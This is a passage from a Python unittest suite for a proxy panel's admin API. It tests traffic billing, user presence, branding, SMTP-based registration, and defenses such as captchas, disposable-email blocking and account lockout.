        before_bytes = users_before[uid]

        clash_state = {"down": 700000, "up": 300000, "g_down": 1000000, "g_up": 500000}

        class _MockClashTrafficHandler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                payload = json.dumps({
                    "downloadTotal": clash_state["g_down"],
                    "uploadTotal": clash_state["g_up"],
                    "connections": [
                        {
                            "id": "c-existing-1",
                            "upload": clash_state["up"],
                            "download": clash_state["down"],
                            "chains": [f"out-sub-{uid}"],
                            "metadata": {"sourceIP": "203.0.113.99", "sourcePort": "51111"},
                        }
                    ],
                }).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(payload)

            def log_message(self, *args):
                pass

        clash_srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _MockClashTrafficHandler)
        clash_port = clash_srv.server_address[1]
        threading.Thread(target=clash_srv.serve_forever, daemon=True).start()
        try:
            sync_script = self.srv_mod.build_node_sync_script(f"http://127.0.0.1:{self.port}", "agent-tok-1")
            m = _re.search(r"python3 - \"\$MASTER_URL\" \"\$TOKEN\" << 'PY_TRAFFIC_EOF' >/dev/null 2>&1 \|\| true\n([\s\S]*?)\nPY_TRAFFIC_EOF", sync_script)
            self.assertIsNotNone(m)
            py_code = m.group(1).replace("http://127.0.0.1:9090", f"http://127.0.0.1:{clash_port}")

            # 1. Unwritable state location (parent is a regular file) must abort before reporting traffic
            blocker = os.path.join(self.tmpdir, "state_blocker_file")
            with open(blocker, "w") as bf:
                bf.write("not a dir")
            bad_env = os.environ.copy()
            bad_env["KOMARI_SB_STATE_FILE"] = os.path.join(blocker, "sb_state.json")
            p_bad = _sub.run(
                [sys.executable, "-c", py_code, f"http://127.0.0.1:{self.port}", "agent-tok-1"],
                capture_output=True, text=True, env=bad_env, timeout=10,
            )
            self.assertEqual(p_bad.returncode, 0)

            st_u1, _, raw_u1 = self._request(
                "GET", "/api/node-mgr/sub/users",
                headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
            )
            self.assertEqual(st_u1, 200)
            after_unwritable = {u["id"]: int(u.get("traffic_used_bytes") or 0) for u in json.loads(raw_u1.decode("utf-8"))["users"]}[uid]
            self.assertEqual(after_unwritable, before_bytes)

            # 2. Cold start with writable state file initializes baseline without billing pre-existing lifetime total
            good_state = os.path.join(self.tmpdir, "good_sb_dir", "sb_state.json")
            good_env = os.environ.copy()
            good_env["KOMARI_SB_STATE_FILE"] = good_state
            p_cold = _sub.run(
                [sys.executable, "-c", py_code, f"http://127.0.0.1:{self.port}", "agent-tok-1"],
                capture_output=True, text=True, env=good_env, timeout=10,
            )
            self.assertEqual(p_cold.returncode, 0)
            self.assertTrue(os.path.exists(good_state))
            with open(good_state) as sf:
                saved = json.load(sf)
            self.assertEqual(saved["global_total"], 1500000)

            st_u2, _, raw_u2 = self._request(
                "GET", "/api/node-mgr/sub/users",
                headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
            )
            self.assertEqual(st_u2, 200)
            after_cold = {u["id"]: int(u.get("traffic_used_bytes") or 0) for u in json.loads(raw_u2.decode("utf-8"))["users"]}[uid]
            self.assertEqual(after_cold, before_bytes)

            # 3. Subsequent tick only charges real delta (1000 down + 500 up = 1500)
            clash_state["down"] += 1000
            clash_state["up"] += 500
            clash_state["g_down"] += 1000
            clash_state["g_up"] += 500
            p_delta = _sub.run(
                [sys.executable, "-c", py_code, f"http://127.0.0.1:{self.port}", "agent-tok-1"],
                capture_output=True, text=True, env=good_env, timeout=10,
            )
            self.assertEqual(p_delta.returncode, 0)
            st_u3, _, raw_u3 = self._request(
                "GET", "/api/node-mgr/sub/users",
                headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
            )
            self.assertEqual(st_u3, 200)
            after_delta = {u["id"]: int(u.get("traffic_used_bytes") or 0) for u in json.loads(raw_u3.decode("utf-8"))["users"]}[uid]
            self.assertEqual(after_delta - before_bytes, 1500)
        finally:
            clash_srv.shutdown()
            clash_srv.server_close()

    def test_user_online_presence_persistence_and_ui_controls(self):
        adm_hdrs = {"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key}
        st_c, _, raw_c = self._request(
            "POST",
            "/api/node-mgr/sub/users/create",
            body={
                "username": "presence_u1",
                "name": "PresenceUser",
                "password": "StrongUserPass!88",
                "max_devices": 5,
            },
            headers=adm_hdrs,
        )
        self.assertEqual(st_c, 200)
        u_init = json.loads(raw_c.decode("utf-8"))["user"]
        uid = u_init["id"]
        self.assertFalse(u_init["is_online"])
        self.assertEqual(u_init["last_seen"], 0)

        # Report two active client IPs from agent-tok-1 (srv-uuid-1)
        st_rep, _, _ = self._request(
            "POST",
            "/api/node-mgr/agent/report-traffic",
            body={
                "traffic": {str(uid): 2048},
                "active_clients": {str(uid): ["203.0.113.21", "198.51.100.34"]},
            },
            headers={"X-Forwarded-For": "203.0.113.10", "X-Agent-Token": "agent-tok-1"},
        )
        self.assertEqual(st_rep, 200)

        st_u1, _, raw_u1 = self._request("GET", "/api/node-mgr/sub/users", headers=adm_hdrs)
        self.assertEqual(st_u1, 200)
        matched1 = [x for x in json.loads(raw_u1.decode("utf-8"))["users"] if x["id"] == uid][0]
        self.assertTrue(matched1["is_online"])
        self.assertEqual(matched1["online_proxy_devices"], 2)
        self.assertEqual(matched1["online_devices"], 2)
        self.assertGreater(matched1["last_seen"], 0)
        self.assertIsNotNone(matched1["last_seen_ago"])
        self.assertEqual(matched1["last_seen_server"], "srv-uuid-1")
        self.assertEqual(len(matched1["active_devices"]), 2)
        self.assertTrue(all(d.get("server_uuid") == "srv-uuid-1" for d in matched1["active_devices"]))

        # Simulate active device sessions expiring (going offline past PROXY_DEVICE_WINDOW)
        conn = sqlite3.connect(self.srv_mod.NODES_DB)
        old_ts = matched1["last_seen"]
        past_ts = old_ts - 7200
        conn.execute("UPDATE user_device_sessions SET last_seen = ? WHERE sub_id = ?", (past_ts, uid))
        conn.commit()
        conn.close()

        st_u2, _, raw_u2 = self._request("GET", "/api/node-mgr/sub/users", headers=adm_hdrs)
        self.assertEqual(st_u2, 200)
        matched2 = [x for x in json.loads(raw_u2.decode("utf-8"))["users"] if x["id"] == uid][0]
        self.assertFalse(matched2["is_online"])
        self.assertEqual(matched2["online_proxy_devices"], 0)
        # Persistent last_seen on subscriptions survives session expiry
        self.assertEqual(matched2["last_seen"], old_ts)
        self.assertIsNotNone(matched2["last_seen_ago"])
        self.assertEqual(matched2["last_seen_server"], "srv-uuid-1")
        self.assertIn(matched2["last_seen_ip"], ("203.0.113.21", "198.51.100.34"))

        # Verify UI template contains presence summary bar, filter/sort, and device toggle controls
        with open(os.path.join(REPO_ROOT, "admin-spa", "index.html"), "r", encoding="utf-8") as f:
            html = f.read()
        for token in (
            'id="usersPresenceBar"',
            'id="btnUsersFilterOnline"',
            'id="userSearchInput"',
            'id="userSortSelect"',
            "function toggleUserDevices",
            "function formatAgoShort",
            "u.online_proxy_devices",
            "u.last_seen_ago",
        ):
            self.assertIn(token, html)

    def test_traffic_home_default_tab_trend_and_highlights(self):
        adm_hdrs = {"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key}
        # Seed active user session + traffic so highlights & trend populate cleanly
        st_c, _, raw_c = self._request(
            "POST",
            "/api/node-mgr/sub/users/create",
            body={"username": "top_home_u", "name": "TopHomeUser", "password": "StrongUserPass!77", "max_devices": 3},
            headers=adm_hdrs,
        )
        self.assertEqual(st_c, 200)
        uid = json.loads(raw_c.decode("utf-8"))["user"]["id"]
        self._request(
            "POST",
            "/api/node-mgr/agent/report-traffic",
            body={
                "traffic": {str(uid): 8192},
                "node_traffic": {"1": 8192},
                "server_traffic": 8192,
                "active_clients": {str(uid): ["203.0.113.77"]},
            },
            headers={"X-Forwarded-For": "203.0.113.10", "X-Agent-Token": "agent-tok-1"},
        )

        st_r, _, raw_r = self._request("GET", "/api/node-mgr/traffic/rankings?period=day", headers=adm_hdrs)
        self.assertEqual(st_r, 200)
        data = json.loads(raw_r.decode("utf-8"))
        self.assertTrue(data["ok"])
        self.assertIn("daily_trend", data)
        self.assertEqual(len(data["daily_trend"]), 14)
        self.assertIn("nic_bytes", data["daily_trend"][-1])
        self.assertIn("node_bytes", data["daily_trend"][-1])
        self.assertIn("user_bytes", data["daily_trend"][-1])

        self.assertIn("highlights", data)
        hl = data["highlights"]
        self.assertGreaterEqual(hl["online_user_count"], 1)
        self.assertGreaterEqual(hl["online_device_count"], 1)
        self.assertIsNotNone(hl["most_active_user"])
        self.assertEqual(hl["most_active_user"]["id"], uid)
        self.assertIsNotNone(hl["busiest_server"])
        self.assertTrue(bool(hl["busiest_server"]["name"]))

        with open(os.path.join(REPO_ROOT, "admin-spa", "index.html"), "r", encoding="utf-8") as f:
            html = f.read()
        for token in (
            "activeTab: 'traffic'",
            "switchTab('traffic')",
            'id="homeMostActiveUserCard"',
            'id="homeBusiestServerCard"',
            'id="dailyTrendCanvas"',
            'id="homeUserRankList"',
            'id="homeServerRankList"',
            "function renderDailyTrendChart",
            "function switchDailyTrendStyle",
            'id="btnTrendStyleLine"',
            'id="btnTrendStyleBar"',
            "function renderTrafficHighlights",
            "function renderHomeDualRankings",
            "trafficTab: 'node'",
            "homeServerMetric: 'node'",
        ):
            self.assertIn(token, html)
        self.assertNotIn('id="tabBtnTrafficNic"', html)
        self.assertNotIn('id="btnHomeSrvNic"', html)
        self.assertNotIn("用户实耗流量", html)

    def test_custom_panel_name_branding_and_ui(self):
        # 1. Public branding endpoint returns default 'Komari Pro' without auth
        st_pub0, _, raw_pub0 = self._request(
            "GET",
            "/api/node-mgr/system/branding",
            headers={"X-Forwarded-For": "203.0.113.99"},
        )
        self.assertEqual(st_pub0, 200)
        pub0 = json.loads(raw_pub0.decode("utf-8"))
        self.assertEqual(pub0["panel_name"], "Komari Pro")
        self.assertEqual(pub0["panel_logo"], "🌸")

        # 2. Unauthenticated write to /api/node-mgr/system/configs is rejected (401)
        st_unauth, _, _ = self._request(
            "POST",
            "/api/node-mgr/system/configs",
            body={"panel_name": "EvilPanel"},
            headers={"X-Forwarded-For": "203.0.113.99"},
        )
        self.assertEqual(st_unauth, 401)

        # 3. Admin saves custom panel_name & panel_logo -> both public branding & admin configs reflect it
        adm_hdrs = {"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key}
        st_save, _, raw_save = self._request(
            "POST",
            "/api/node-mgr/system/configs",
            body={"panel_name": "SkyCloud Pro", "panel_logo": "🚀"},
            headers=adm_hdrs,
        )
        self.assertEqual(st_save, 200)
        self.assertTrue(json.loads(raw_save.decode("utf-8"))["ok"])

        st_pub1, _, raw_pub1 = self._request(
            "GET",
            "/api/node-mgr/system/branding",
            headers={"X-Forwarded-For": "203.0.113.99"},
        )
        self.assertEqual(st_pub1, 200)
        pub1 = json.loads(raw_pub1.decode("utf-8"))
        self.assertEqual(pub1["panel_name"], "SkyCloud Pro")
        self.assertEqual(pub1["panel_logo"], "🚀")

        # Image URL logo works and unsafe SVG/script URI falls back to default
        self._request(
            "POST",
            "/api/node-mgr/system/configs",
            body={"panel_logo": "https://example.com/logo.png"},
            headers=adm_hdrs,
        )
        _, _, raw_pub2 = self._request("GET", "/api/node-mgr/system/branding", headers={"X-Forwarded-For": "203.0.113.99"})
        self.assertEqual(json.loads(raw_pub2.decode("utf-8"))["panel_logo"], "https://example.com/logo.png")

        self._request(
            "POST",
            "/api/node-mgr/system/configs",
            body={"panel_logo": "data:image/svg+xml;base64,PHN2Zz48L3N2Zz4="},
            headers=adm_hdrs,
        )
        _, _, raw_pub3 = self._request("GET", "/api/node-mgr/system/branding", headers={"X-Forwarded-For": "203.0.113.99"})
        self.assertEqual(json.loads(raw_pub3.decode("utf-8"))["panel_logo"], "🌸")

        st_cfg, _, raw_cfg = self._request("GET", "/api/node-mgr/system/configs", headers=adm_hdrs)
        self.assertEqual(st_cfg, 200)
        self.assertEqual(json.loads(raw_cfg.decode("utf-8"))["configs"]["panel_name"], "SkyCloud Pro")

        # 4. Admin SPA & User Portal both wire dynamic branding cleanly
        with open(os.path.join(REPO_ROOT, "admin-spa", "index.html"), "r", encoding="utf-8") as f:
            adm_html = f.read()
        for token in (
            'id="cfgPanelName"',
            'id="cfgPanelLogo"',
            'id="cfgPanelLogoFile"',
            'id="sidebarBrandTitle"',
            'id="sidebarBrandLogoBox"',
            'id="mobileBrandSubtitle"',
            'id="mobileBrandLogoBox"',
            'id="loginBrandTitle"',
            'id="loginBrandLogoBox"',
            "function applyPanelBrandName",
            "function applyPanelBrandLogo",
            "/api/node-mgr/system/branding",
        ):
            self.assertIn(token, adm_html)
        self.assertNotIn('id="enableBbrBtn"', adm_html)
        self.assertNotIn("/api/node-mgr/bbr/enable", adm_html)

        with open(os.path.join(REPO_ROOT, "user-portal", "index.html"), "r", encoding="utf-8") as f:
            portal_html = f.read()
        for token in (
            'id="portalBrandTitle"',
            'id="portalHeaderLogoBox"',
            'id="portalLoginLogoBox"',
            "function applyPortalBrand",
            "/api/node-mgr/system/branding",
        ):
            self.assertIn(token, portal_html)

    def test_user_portal_personal_traffic_stats_and_ui(self):
        adm_hdrs = {"X-Forwarded-For": "203.0.113.88", "X-Admin-Token": self.admin_key}
        st1, _, raw1 = self._request(
            "POST",
            "/api/node-mgr/sub/users/create",
            body={"name": "pstats_u1", "username": "pstats_u1", "password": "UserPass123!"},
            headers=adm_hdrs,
        )
        self.assertEqual(st1, 200)
        u1 = json.loads(raw1.decode("utf-8"))["user"]

        st2, _, raw2 = self._request(
            "POST",
            "/api/node-mgr/sub/users/create",
            body={"name": "pstats_u2", "username": "pstats_u2", "password": "UserPass456!"},
            headers=adm_hdrs,
        )
        self.assertEqual(st2, 200)
        u2 = json.loads(raw2.decode("utf-8"))["user"]

        # Report distinct per-user traffic through agent-tok-1
        st_rep, _, raw_rep = self._request(
            "POST",
            "/api/node-mgr/agent/report-traffic",
            body={
                "server_traffic": 500000,
                "node_traffic": {},
                "traffic": {str(u1["id"]): 4096, str(u2["id"]): 99999},
            },
            headers={"X-Forwarded-For": "203.0.113.10", "X-Agent-Token": "agent-tok-1"},
        )
        self.assertEqual(st_rep, 200)
        self.assertTrue(json.loads(raw_rep.decode("utf-8"))["ok"])

        # User 1 portal info only shows User 1's own traffic (strictly isolated from User 2 & NIC total)
        pub_hdrs = {"X-Forwarded-For": "198.51.100.89"}
        st_i1, _, raw_i1 = self._request("GET", f"/api/node-mgr/user/info?token={u1['token']}", headers=pub_hdrs)
        self.assertEqual(st_i1, 200)
        p1 = json.loads(raw_i1.decode("utf-8"))["user"]
        ts1 = p1["traffic_stats"]
        self.assertEqual(ts1["today_bytes"], 4096)
        self.assertEqual(ts1["yesterday_bytes"], 0)
        self.assertEqual(ts1["month_bytes"], 4096)
        self.assertEqual(len(ts1["daily_trend"]), 14)
        self.assertEqual(ts1["daily_trend"][-1]["bytes"], 4096)
        self.assertGreaterEqual(len(ts1["monthly_history"]), 1)
        self.assertEqual(ts1["monthly_history"][0]["bytes"], 4096)
        self.assertIn("is_online", p1)
        self.assertIn("last_seen", p1)

        # User 1 login payload also includes isolated personal traffic_stats
        st_l1, _, raw_l1 = self._request(
            "POST",
            "/api/node-mgr/user/login",
            body={"username": "pstats_u1", "password": "UserPass123!"},
            headers=pub_hdrs,
        )
        self.assertEqual(st_l1, 200)
        l1 = json.loads(raw_l1.decode("utf-8"))["user"]
        self.assertEqual(l1["traffic_stats"]["today_bytes"], 4096)

        # User 2 sees only User 2's 99999 bytes
        st_i2, _, raw_i2 = self._request("GET", f"/api/node-mgr/user/info?token={u2['token']}", headers=pub_hdrs)
        self.assertEqual(st_i2, 200)
        ts2 = json.loads(raw_i2.decode("utf-8"))["user"]["traffic_stats"]
        self.assertEqual(ts2["today_bytes"], 99999)
        self.assertEqual(ts2["month_bytes"], 99999)

        # Verify User Portal frontend wires Chart.js personal traffic UI
        with open(os.path.join(REPO_ROOT, "user-portal", "index.html"), "r", encoding="utf-8") as f:
            portal_html = f.read()
        for token in (
            "chart.umd.min.js",
            'id="userTrafficStatsCard"',
            'id="userTodayTraffic"',
            'id="userYesterdayTraffic"',
            'id="userMonthTraffic"',
            'id="userTrafficTrendCanvas"',
            'id="userTrafficDetailList"',
            "function switchUserTrendStyle",
            "function switchUserBreakdownMode",
            "function renderUserTrafficStats",
        ):
            self.assertIn(token, portal_html)

    def test_admin_settings_accordion_submenu_categorization(self):
        with open(os.path.join(REPO_ROOT, "admin-spa", "index.html"), "r", encoding="utf-8") as f:
            adm_html = f.read()

        for token in (
            'id="settingsNavGroup"',
            'id="settingsNavToggle"',
            'id="settingsSubmenu"',
            'id="settingsNavChevron"',
            'id="settingsMobileSubNav"',
            'data-settings-sub="site"',
            'data-settings-sub="security"',
            'data-settings-sub="upgrade"',
            'data-settings-sub="backup"',
            'id="settings-panel-site"',
            'id="settings-panel-security"',
            'id="settings-panel-upgrade"',
            'id="settings-panel-backup"',
            "function handleSettingsMenuClick",
            "function switchSettingsSubTab",
            "function syncSettingsMenuUI",
        ):
            self.assertIn(token, adm_html)

        # Verify each setting belongs cleanly inside its dedicated sub-panel
        upgrade_s = adm_html.index('id="settings-panel-upgrade"')
        security_s = adm_html.index('id="settings-panel-security"')
        site_s = adm_html.index('id="settings-panel-site"')
        backup_s = adm_html.index('id="settings-panel-backup"')
        end_s = adm_html.index("</section>", backup_s)

        self.assertIn('id="btnCheckUpdate"', adm_html[upgrade_s:security_s])
        self.assertIn('id="newAdminPassword"', adm_html[security_s:site_s])
        self.assertIn('id="admin2faStatusBadge"', adm_html[security_s:site_s])
        self.assertIn('id="trustedDevicesList"', adm_html[security_s:site_s])
        self.assertIn('id="cfgPanelName"', adm_html[site_s:backup_s])
        self.assertIn('id="cfgPanelLogo"', adm_html[site_s:backup_s])
        self.assertIn('id="cfgExpireDays"', adm_html[site_s:backup_s])
        self.assertIn("exportFullDataBackup()", adm_html[backup_s:end_s])
        self.assertIn('id="importBackupInput"', adm_html[backup_s:end_s])

    def test_user_registration_smtp_templates_and_ui(self):
        import re
        from unittest.mock import patch

        adm_hdrs = {"X-Forwarded-For": "203.0.113.88", "X-Admin-Token": self.admin_key}
        pub_hdrs = {"X-Forwarded-For": "198.51.100.77"}

        # 1. Default state: registration is closed
        st_rc, _, raw_rc = self._request("GET", "/api/node-mgr/user/register-config", headers=pub_hdrs)
        self.assertEqual(st_rc, 200)
        rc = json.loads(raw_rc.decode("utf-8"))
        self.assertFalse(rc["registration_enabled"])
        self.assertNotIn("smtp_pass", rc)
        self.assertNotIn("smtp_host", rc)

        st_closed, _, _ = self._request(
            "POST",
            "/api/node-mgr/user/register",
            body={"username": "blocked_u", "email": "b@example.com", "password": "Password123!"},
            headers=pub_hdrs,
        )
        self.assertEqual(st_closed, 403)

        st_sc_closed, _, _ = self._request(
            "POST",
            "/api/node-mgr/user/register/send-code",
            body={"email": "b@example.com"},
            headers=pub_hdrs,
        )
        self.assertEqual(st_sc_closed, 403)

        # 2. Email templates catalog & live HTML previews cover all 4 styles
        st_tpl, _, raw_tpl = self._request("GET", "/api/node-mgr/system/email-templates", headers=adm_hdrs)
        self.assertEqual(st_tpl, 200)
        tpl_res = json.loads(raw_tpl.decode("utf-8"))
        tpl_ids = [t["id"] for t in tpl_res["templates"]]
        self.assertEqual(set(tpl_ids), {"aurora", "minimal", "sakura", "cyber"})
        for tid in tpl_ids:
            self.assertIn("683921", tpl_res["previews"][tid])

        # 3. Enable registration & configure SMTP + sakura template; password is never echoed back raw
        st_save, _, _ = self._request(
            "POST",
            "/api/node-mgr/system/configs",
            body={
                "registration_enabled": True,
                "register_require_email_verify": True,
                "register_default_traffic_gb": 5,
                "register_default_expire_days": 30,
                "register_default_max_devices": 2,
                "register_email_whitelist": "example.com",
                "register_email_template": "sakura",
                "smtp_host": "smtp.example.com",
                "smtp_port": 465,
                "smtp_security": "ssl",
                "smtp_user": "noreply@example.com",
                "smtp_pass": "TopSecretSmtpAuth!",
                "smtp_from_name": "Komari Mail",
            },
            headers=adm_hdrs,
        )
        self.assertEqual(st_save, 200)

        st_cfg, _, raw_cfg = self._request("GET", "/api/node-mgr/system/configs", headers=adm_hdrs)
        self.assertEqual(st_cfg, 200)
        cfg_data = json.loads(raw_cfg.decode("utf-8"))["configs"]
        self.assertTrue(cfg_data["registration_enabled"])
        self.assertTrue(cfg_data["smtp_pass_set"])
        self.assertEqual(cfg_data["smtp_pass"], "")
        self.assertEqual(cfg_data["register_email_template"], "sakura")

        # Empty smtp_pass save preserves existing stored password
        self._request(
            "POST",
            "/api/node-mgr/system/configs",
            body={"smtp_pass": "", "register_default_max_devices": 3},
            headers=adm_hdrs,
        )
        self.assertEqual(self.srv_mod.email_ops.get_registration_configs()["smtp_pass"], "TopSecretSmtpAuth!")

        sent_mails = []

        def fake_send_smtp(smtp_cfg, to_email, subject, html_body, text_body="", timeout=12):
            sent_mails.append({
                "smtp_cfg": smtp_cfg,
                "to_email": to_email,
                "subject": subject,
                "html": html_body,
                "text": text_body,
            })

        with patch.object(self.srv_mod.email_ops, "send_smtp_email", side_effect=fake_send_smtp), \
             patch.object(self.srv_mod.security_ops, "generate_captcha_code", return_value="A7K9"):
            # Admin test email works with selected template
            st_te, _, raw_te = self._request(
                "POST",
                "/api/node-mgr/system/test-email",
                body={"to_email": "admin-check@example.com", "template_id": "cyber"},
                headers=adm_hdrs,
            )
            self.assertEqual(st_te, 200)
            self.assertTrue(json.loads(raw_te.decode("utf-8"))["ok"])
            self.assertIn("VERIFICATION CODE", sent_mails[-1]["html"])
            self.assertIn("888888", sent_mails[-1]["html"])

            # Missing SVG captcha is rejected before sending verification email
            st_nocap, _, _ = self._request(
                "POST",
                "/api/node-mgr/user/register/send-code",
                body={"email": "Alice@example.com"},
                headers=pub_hdrs,
            )
            self.assertEqual(st_nocap, 400)

            def _get_cap():
                _, _, cr = self._request("GET", "/api/node-mgr/user/captcha", headers=pub_hdrs)
                return json.loads(cr.decode("utf-8"))["captcha_id"]

            # Public config rejects disallowed domain even with valid SVG captcha
            st_bad_dom, _, _ = self._request(
                "POST",
                "/api/node-mgr/user/register/send-code",
                body={"email": "outsider@other.org", "captcha_id": _get_cap(), "captcha_code": "a7k9"},
                headers=pub_hdrs,
            )
            self.assertEqual(st_bad_dom, 400)

            # Valid domain + valid SVG captcha sends verification email rendered with sakura template
            st_sc, _, raw_sc = self._request(
                "POST",
                "/api/node-mgr/user/register/send-code",
                body={"email": "Alice@example.com", "captcha_id": _get_cap(), "captcha_code": "A7K9"},
                headers=pub_hdrs,
            )
            self.assertEqual(st_sc, 200)
            self.assertTrue(json.loads(raw_sc.decode("utf-8"))["ok"])
            mail_rec = sent_mails[-1]
            self.assertEqual(mail_rec["to_email"], "alice@example.com")
            self.assertIn("#be185d", mail_rec["html"])
            m_code = re.search(r"您的 6 位数字验证码为：(\d{6})", mail_rec["text"])
            self.assertIsNotNone(m_code)
            vcode = m_code.group(1)

            # Immediate resend triggers 60s cooldown (429)
            st_cd, _, raw_cd = self._request(
                "POST",
                "/api/node-mgr/user/register/send-code",
                body={"email": "alice@example.com", "captcha_id": _get_cap(), "captcha_code": "A7K9"},
                headers=pub_hdrs,
            )
            self.assertEqual(st_cd, 429)
            self.assertGreater(json.loads(raw_cd.decode("utf-8"))["retry_after"], 0)

        # Wrong verification code fails cleanly
        st_wrong, _, _ = self._request(
            "POST",
            "/api/node-mgr/user/register",
            body={"username": "alice_reg", "email": "alice@example.com", "email_code": "000000", "password": "RegPass123!"},
            headers=pub_hdrs,
        )
        self.assertEqual(st_wrong, 400)

        # Valid registration succeeds & assigns configured default quota/devices
        st_reg, _, raw_reg = self._request(
            "POST",
            "/api/node-mgr/user/register",
            body={"username": "alice_reg", "email": "alice@example.com", "email_code": vcode, "password": "RegPass123!"},
            headers=pub_hdrs,
        )
        self.assertEqual(st_reg, 200)
        reg_res = json.loads(raw_reg.decode("utf-8"))
        self.assertTrue(reg_res["ok"])
        self.assertEqual(reg_res["user"]["username"], "alice_reg")
        self.assertEqual(reg_res["user"]["traffic_limit_bytes"], 5 * (1024 ** 3))
        self.assertEqual(reg_res["user"]["max_devices"], 3)
        self.assertTrue(bool(reg_res["user"]["expire_time"]))

        # Newly registered user can immediately log in via password
        st_ul, _, raw_ul = self._request(
            "POST",
            "/api/node-mgr/user/login",
            body={"username": "alice_reg", "password": "RegPass123!"},
            headers=pub_hdrs,
        )
        self.assertEqual(st_ul, 200)
        self.assertEqual(json.loads(raw_ul.decode("utf-8"))["token"], reg_res["token"])

        # Reset registration_enabled back to False so test suite remains isolated
        self._request(
            "POST",
            "/api/node-mgr/system/configs",
            body={"registration_enabled": False},
            headers=adm_hdrs,
        )

        # Verify Admin SPA & User Portal UI wire registration controls & template preview
        with open(os.path.join(REPO_ROOT, "admin-spa", "index.html"), "r", encoding="utf-8") as f:
            adm_html = f.read()
        for token in (
            'data-settings-sub="register"',
            'id="settings-panel-register"',
            'id="cfgRegEnabled"',
            'id="cfgSmtpHost"',
            'id="cfgSmtpPass"',
            'id="emailTemplateCards"',
            'id="emailTemplatePreviewFrame"',
            "function saveRegistrationSettings",
            "function sendTestRegistrationEmail",
            "function selectEmailTemplate",
        ):
            self.assertIn(token, adm_html)

        with open(os.path.join(REPO_ROOT, "user-portal", "index.html"), "r", encoding="utf-8") as f:
            portal_html = f.read()
        for token in (
            'id="authModeTabs"',
            'id="registerFormBox"',
            'id="regEmailCodeInput"',
            'id="btnSendRegCode"',
            "function loadRegisterConfig",
            "function sendRegisterEmailCode",
            "function handleRegisterSubmit",
        ):
            self.assertIn(token, portal_html)

    def test_anti_bruteforce_svg_captcha_disposable_email_hourly_cap_and_account_lock(self):
        from unittest.mock import patch

        adm_hdrs = {"X-Forwarded-For": "203.0.113.88", "X-Admin-Token": self.admin_key}
        pub_hdrs = {"X-Forwarded-For": "198.51.100.130"}

        # 1. Offline SVG Captcha endpoint returns data URI & is strictly single-use
        st_cap, _, raw_cap = self._request("GET", "/api/node-mgr/user/captcha", headers=pub_hdrs)
        self.assertEqual(st_cap, 200)
        cap_json = json.loads(raw_cap.decode("utf-8"))
        self.assertTrue(cap_json["captcha_id"])
        self.assertTrue(cap_json["image_data"].startswith("data:image/svg+xml;base64,"))

        with patch.object(self.srv_mod.security_ops, "generate_captcha_code", return_value="Z9M3"):
            _, _, raw_c2 = self._request("GET", "/api/node-mgr/user/captcha", headers=pub_hdrs)
            cid2 = json.loads(raw_c2.decode("utf-8"))["captcha_id"]
            # Wrong guess consumes the challenge (prevents guessing the same image twice)
            ok1, _ = self.srv_mod.security_ops.verify_and_consume_captcha(cid2, "XXXX")
            self.assertFalse(ok1)
            ok2, _ = self.srv_mod.security_ops.verify_and_consume_captcha(cid2, "Z9M3")
            self.assertFalse(ok2)

        # 2. Disposable email rejection + global hourly SMTP melt-breaker
        self._request(
            "POST",
            "/api/node-mgr/system/configs",
            body={
                "registration_enabled": True,
                "register_require_email_verify": True,
                "register_captcha_enabled": True,
                "register_block_disposable_email": True,
                "register_email_whitelist": "",
                "register_smtp_hourly_limit": 2,
                "smtp_host": "smtp.example.com",
                "smtp_port": 465,
                "smtp_security": "ssl",
                "smtp_user": "noreply@example.com",
                "smtp_pass": "Secret123!",
            },
            headers=adm_hdrs,
        )
        # Clear any prior test send logs before testing hourly quota=2
        with sqlite3.connect(self.srv_mod.NODES_DB) as conn:
            self.srv_mod.security_ops.ensure_security_tables(conn)
            conn.execute("DELETE FROM email_send_events")
            conn.commit()

        with patch.object(self.srv_mod.email_ops, "send_smtp_email", return_value=None), \
             patch.object(self.srv_mod.security_ops, "generate_captcha_code", return_value="W4P8"):
            def _cap():
                _, _, r = self._request("GET", "/api/node-mgr/user/captcha", headers=pub_hdrs)
                return json.loads(r.decode("utf-8"))["captcha_id"]

            # Disposable email domains must be rejected cleanly
            for throwaway in ("bot1@yopmail.com", "bot2@sub.tempmail.plus"):
                st_disp, _, _ = self._request(
                    "POST",
                    "/api/node-mgr/user/register/send-code",
                    body={"email": throwaway, "captcha_id": _cap(), "captcha_code": "W4P8"},
                    headers=pub_hdrs,
                )
                self.assertEqual(st_disp, 400)

            # Two valid emails succeed; third trips global hourly SMTP cap (429)
            for idx in (1, 2):
                st_ok_e, _, _ = self._request(
                    "POST",
                    "/api/node-mgr/user/register/send-code",
                    body={"email": f"real{idx}@gmail.com", "captcha_id": _cap(), "captcha_code": "W4P8"},
                    headers=pub_hdrs,
                )
                self.assertEqual(st_ok_e, 200)

            st_cap_hit, _, _ = self._request(
                "POST",
                "/api/node-mgr/user/register/send-code",
                body={"email": "real3@gmail.com", "captcha_id": _cap(), "captcha_code": "W4P8"},
                headers=pub_hdrs,
            )
            self.assertEqual(st_cap_hit, 429)

        # 3. Cross-IP per-account brute-force protection & adaptive captcha on /api/node-mgr/user/login
        self._request(
            "POST",
            "/api/node-mgr/sub/users/create",
            body={"name": "lock_target", "username": "lock_target", "password": "RealStrongPassword9!"},
            headers=adm_hdrs,
        )
        # Attacker rotates 4 different IPs: after 2 failures, captcha is required even for right password!
        for i, fake_ip in enumerate(["198.51.100.141", "198.51.100.142", "198.51.100.143"]):
            st_f, _, raw_f = self._request(
                "POST",
                "/api/node-mgr/user/login",
                body={"username": "lock_target", "password": "wrong_guess"},
                headers={"X-Forwarded-For": fake_ip},
            )
            self.assertEqual(st_f, 401)
            if i >= 1:
                self.assertTrue(json.loads(raw_f.decode("utf-8")).get("require_captcha"))

        # Even if a rotated IP guesses the RIGHT password now, missing SVG captcha blocks it (401)
        st_right_nocap, _, raw_rn = self._request(
            "POST",
            "/api/node-mgr/user/login",
            body={"username": "lock_target", "password": "RealStrongPassword9!"},
